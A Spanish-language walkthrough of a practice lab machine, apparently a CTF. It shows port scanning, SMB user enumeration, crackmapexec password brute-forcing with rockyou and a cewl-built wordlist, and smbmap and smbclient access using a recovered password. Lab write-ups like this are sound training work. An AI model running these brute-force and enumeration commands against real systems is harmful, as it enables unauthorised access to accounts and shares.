<img width="554" alt="image" src="https://github.com/user-attachments/assets/6dc0ef73-179a-4478-9b66-bd0f14159ffc">


Comenzamos con un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 172.17.0.2**


<img width="185" alt="image" src="https://github.com/user-attachments/assets/f8d50cc8-c603-4293-9135-3cd30a7b08a6">


Seguimos con un **enum4linux 172.17.0.2**, Donde descubrimos dos usuario **memehydra** y **memesploit**


<img width="323" alt="image" src="https://github.com/user-attachments/assets/258c1b2c-604f-419b-a333-b733a63bbd95">


Descubriendo los directorios compartidos por los puertos **139** y **445**


<img width="315" alt="image" src="https://github.com/user-attachments/assets/b1688bc5-da3a-4335-b36e-3916332bf0d2">


Teniendo los usuarios, ya solo nos queda realizar fuerza bruta **crackmapexec smb 172.17.0.2 -u 'memesploit' -p /usr/share/wordlists/rockyou.txt**
descubriendo su contraseña.


<img width="475" alt="image" src="https://github.com/user-attachments/assets/781b1516-8d9f-40a3-9c7f-b9731155c89c">


Como vemos tenemos un usuario y una contraseña pero no tenemos permisos ni acceso a nada, lo cual nos llevará a añadir la máquina victima al **/etc/host**, de esta forma veremos la web que corre por este puerto


<img width="826" alt="image" src="https://github.com/user-attachments/assets/992552d9-e4c4-40fb-9727-cceb87ed47a6">


Tras esto, deberemos crear un diccionario personalizado, con el contenido que tiene la web, para ello usaremos **cewl -w diccionario_personalizado.txt http://memehydra.dl**


<img width="367" alt="image" src="https://github.com/user-attachments/assets/f0a26746-27e5-4aa5-b833-a326bf4546b2">


Ahora volveremos a usar **crackmapexec smb 172.17.0.2 -u 'memehydra' -p diccionario_personalizado.txt** y obtendremos la pass de este usuario


<img width="436" alt="image" src="https://github.com/user-attachments/assets/0e7693d5-8a1e-4429-9486-d234ba483b06">


Ahora veremos los persmisos del usuario **memehydra** sobre el **SMB**, para esto haremos **smbmap -H 172.17.0.2 -u memehydra -p fuerzabrutasiempre**


<img width="476" alt="image" src="https://github.com/user-attachments/assets/3a35c5ee-141e-4cb8-980f-5215a402babd">


Ahora entraremos en el directorio para ver el contenido **smbclient -L //172.17.0.2 -U memehydra**











